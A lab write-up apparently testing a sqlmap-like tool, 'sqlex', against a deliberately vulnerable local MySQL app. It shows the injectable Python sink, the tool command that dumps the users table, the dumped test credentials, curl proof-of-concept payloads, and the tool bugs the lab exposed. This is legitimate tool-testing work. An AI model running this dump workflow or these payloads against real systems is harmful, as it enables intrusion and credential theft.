# LAB-01 — MySQL boolean-based blind (GET parameter)

**Target** `http://127.0.0.1:8000/mysql/product?id=1`
**Transcript** [`../transcripts/LAB-01-mysql-boolean-get.txt`](../transcripts/LAB-01-mysql-boolean-get.txt)

## The sink

```python
q = "SELECT id,name,category,price FROM products WHERE id = %s AND released=1" % request.args.get("id", "1")
try:
    return render(my_all(q))
except Exception:
    return render([])          # errors are swallowed
```

`id` is concatenated into a numeric context. The `except` branch hides SQL
errors, so the only channel is whether the query returned a row:

| `id` | response |
| --- | --- |
| `1` | 208 bytes, product listed |
| `999` | 181 bytes, "No products matched" |

That is a clean boolean oracle and nothing else — no error text, no timing.

## The run

```sh
sqlex -u "http://127.0.0.1:8000/mysql/product?id=1" -t B -b --flush-session --threads 8 \
      --banner --current-user --current-db --hostname --dbs \
      -D shop --tables -T users --columns --dump \
      --output-json findings.jsonl --report sqli.md
```

## Result

```
[SUCCESS] 'id' is vulnerable
  Backend  : MySQL
  Technique: boolean-based blind
  Title    : AND boolean-based blind - WHERE or HAVING clause
  Evidence : true/false pair differentiated by Content Length, Page Ratio;
             5 independent arithmetic conditions reproduced the split
```

The evidence line is the part worth reading: a single true/false pair can differ
for unrelated reasons, so five further arithmetic conditions (`2*3*8=6*8`,
`3*2>(1*5)`, …) are fired and required to reproduce the same split before the
finding is accepted.

Enumeration recovered the whole structure and then the table:

```
[INFO] banner: '8.4.11'
[INFO] current user: 'root@%'
[INFO] current database: 'shop'
[INFO] hostname: 'e8eb30d34fbf'
[INFO] available databases:
  [1] mysql          [4] sys
  [2] information_schema  [5] shop
  [3] performance_schema  [6] legacy_hr

+-------------------+----+-------------------+-------+---------------+
| email             | id | password          | role  | username      |
+-------------------+----+-------------------+-------+---------------+
| admin@shop.local  | 1  | s3cr3t_adm1n_p4ss | admin | administrator |
| carlos@shop.local | 3  | montoya           | user  | carlos        |
| null@shop.local   | 4  | g0ph3r_r0cks      | user  | nullneun      |
| wiener@shop.local | 2  | peter             | user  | wiener        |
+-------------------+----+-------------------+-------+---------------+
```

## Ground truth

```
$ docker exec sqlex-mysql mysql -uroot -plabroot shop -e "SELECT id,username,password,email,role FROM users;"
1  administrator  s3cr3t_adm1n_p4ss  admin@shop.local   admin
2  wiener         peter              wiener@shop.local  user
3  carlos         montoya            carlos@shop.local  user
4  nullneun       g0ph3r_r0cks       null@shop.local    user
```

Every field matches, and each row holds together — id 3 carries carlos's e-mail
*and* carlos's password. Rows come back ordered by the deterministic sort the
dump imposes (see below), not by primary key.

## Reporting output

The same run wrote a machine-readable finding and a submission-ready report.
The JSONL carries the pair that matters for triage — the payload and its
**control**:

```json
"curl_poc":         "curl -sS -k -i '...?id=1%20AND%2007180%3D7180'",
"curl_poc_control": "curl -sS -k -i '...?id=1%20AND%201%3D2'",
"evidence":         "true/false pair differentiated by Content Length, Page Ratio; 5 independent arithmetic conditions reproduced the split",
"cvss":             "9.8 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)"
```

Two requests differing only in the truth value of an SQL expression is the whole
argument for the bug, and a reviewer can run both by hand in ten seconds. The
markdown report ([`LAB-01-report.md`](../transcripts/LAB-01-report.md)) wraps
that into reproduction steps, impact and remediation.

The dump is also written to CSV under the per-target session directory
(`~/.sqlex/<host>/<hash>/dump/<db>/<table>.csv`):

```csv
email,id,password,role,username
admin@shop.local,1,s3cr3t_adm1n_p4ss,admin,administrator
carlos@shop.local,3,montoya,user,carlos
null@shop.local,4,g0ph3r_r0cks,user,nullneun
wiener@shop.local,2,peter,user,wiener
```

That session is also what makes an interrupted run resumable — extracted values
are checkpointed per character, so re-running continues instead of restarting.
[LAB-19](LAB-19.md) measures that directly. `--flush-session` (used in every lab
here) forces a cold run, so these transcripts measure real extraction work rather
than cache hits.

## What this lab proved, and what it broke

This is the lab that exposed most of the extraction defects, because it is the
only one that checks a large body of extracted data against a known table:

- Extraction returned empty strings for everything — the stored true/false
  discriminators never compared equal ([FIXES.md #1](../FIXES.md)).
- `--dbs` listed one database instead of six; row pagination was a stub (#3).
- `--tables` returned blanks; `{db}` was substituted as an identifier into a
  string-literal position (#4).
- Every extracted character resolved to a space once the query contained an `=`
  of its own, because the binary search rewrote the first `=` in the whole probe
  rather than the template's comparison (#5).
- The dump was **wrong but plausible**: `carlos` appeared with `wiener`'s e-mail,
  because each column was fetched by its own unordered `LIMIT n,1` (#6). This is
  the one worth dwelling on — nothing in the output looked broken.

2,485 requests, 12.2s, with `--threads 8`.
